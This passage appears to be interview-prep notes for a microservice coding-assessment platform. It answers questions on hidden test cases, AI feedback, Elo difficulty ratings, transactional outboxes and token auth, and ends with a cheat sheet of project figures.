**"How do you keep hidden test cases secret?"**
> Structurally: the API response type can't represent a hidden case, question
> data is filtered with an allow-list, the sandbox has no network and no access
> to the database, and the AI never sees hidden cases.

**"How does the AI fit in without being unfair?"**
> It never decides the score; test cases do. It gives feedback and a follow-up
> question. If it's down, feedback is null and grading is unaffected. Every
> call is logged for budgets and for reproducing disputed feedback.

**"How does adaptive difficulty work?"**
> Elo: each attempt is a match between the user and the question. Both ratings
> update using the partial score. Questions self-correct over time. I chose Elo
> over IRT because IRT needs hundreds of responses per question.

**"How do you handle two people typing at once in a room?"**
> Every edit is saved with its version under a unique `(room_id, version)`
> constraint. If two clash, one insert fails, and that client rebases and
> retries. The database does the concurrency control. A CRDT solves offline,
> peer-to-peer editing, which this doesn't need.

**"Why did you split it into microservices?"**
> To build the patterns properly: database per service, events with delivery
> guarantees, a gateway, failure isolation. Real benefits came with it: only
> the execution service touches the Docker socket, grading scales on its own,
> and AI or ratings going down no longer affects grading. I'd also say
> honestly that at this size a modular monolith is simpler, and the costs are
> eventual consistency and 19 containers instead of 3.

**"How do services share data without a shared database?"**
> Two ways. If a service needs an answer now, it calls the owner over HTTP,
> for example the grader fetching the answer key. If it only needs to know
> that something happened, it listens for an event, for example the rating
> service hearing `submission.graded`. Some data is copied into the reader
> (the user's rating in the auth service), with exactly one owner and a
> version check so an old update can't overwrite a newer one.

**"What's the dual-write problem and how did you solve it?"**
> Saving to your database and publishing to a broker are two writes; a crash
> between them loses the event or publishes one for a change that rolled back.
> I used a transactional outbox: the event is inserted into an
> `outbox_events` table in the same transaction as the change, and a relay
> publishes it afterwards. Delivery is at least once, so every consumer has
> an inbox table of processed event ids and skips duplicates.

**"How does auth work across eight services?"**
> The auth service signs RS256 tokens with a private key only it has. Every
> other service verifies tokens with the public key, locally, so no service
> calls auth on each request, and no other service can forge a token. The
> algorithm is pinned, which blocks the RS256-to-HS256 confusion attack.

**"What if a service is down?"**
> It depends which one. Grading only needs the submission, question and
> execution services. If RabbitMQ, ratings or AI are down, grading still works
> and the events wait in the outbox. If the question service is down, a test
> already in progress still works, because its questions were snapshotted
> when it started.

**"What would you improve first?"**
> Per-user rate limiting on submissions, since the sandbox is the most
> expensive resource and isn't metered yet. Then CI, then a load test.

**"Tell me about a hard bug."**
> Use bug 3 from section 19 (the security fix that undid itself) or bug 2
> (output flood).

---

## 23. Cheat sheet: numbers to remember

| | |
| --- | --- |
| Languages | 5 (Python, JavaScript, C++, Java, Go) |
| Question types | 3 (code, SQL, MCQ) |
| Tests | 168: 115 unit (22 need Linux/macOS), 36 architecture, 17 sandbox-attack (need Docker); plus an end-to-end smoke test |
| Code size | ~9,500 lines Python, ~2,000 lines TypeScript |
| Database | one per service (7 with tables; execution is stateless) |
| Design decisions documented | 12 ADRs |
| Services | 8 (auth, question, submission, execution, assessment, rating, ai, room) |
| Containers (local) | 19 (16 app processes + Postgres, RabbitMQ, NGINX) |
| Event types | 5 (submission.graded/failed, rating.user/question_updated, ai.review_completed) |
| Event retries before dead-letter | 5 |
| Bugs written up | 12 |
| Submission accept time | ~25 ms |
| Pooled sandbox run | ~411 ms (2× faster than unpooled) |
| Sandbox limits | 256 MB memory, no swap, 64 processes, 10 s timeout, 64 KB output, 32 MB workspace |
| Tokens | 15-min access, 14-day rotating refresh |
| Max retries per submission | 3 |
| Container reuse cap | 50 runs |
| AI budget | 50 calls/user/day |
| Proctoring | 2 warnings, auto-submit on the 3rd violation |
| Elo K-factors | User 32 → 16 after 30 attempts; question 8 |
| Worker poll interval | 1 second |
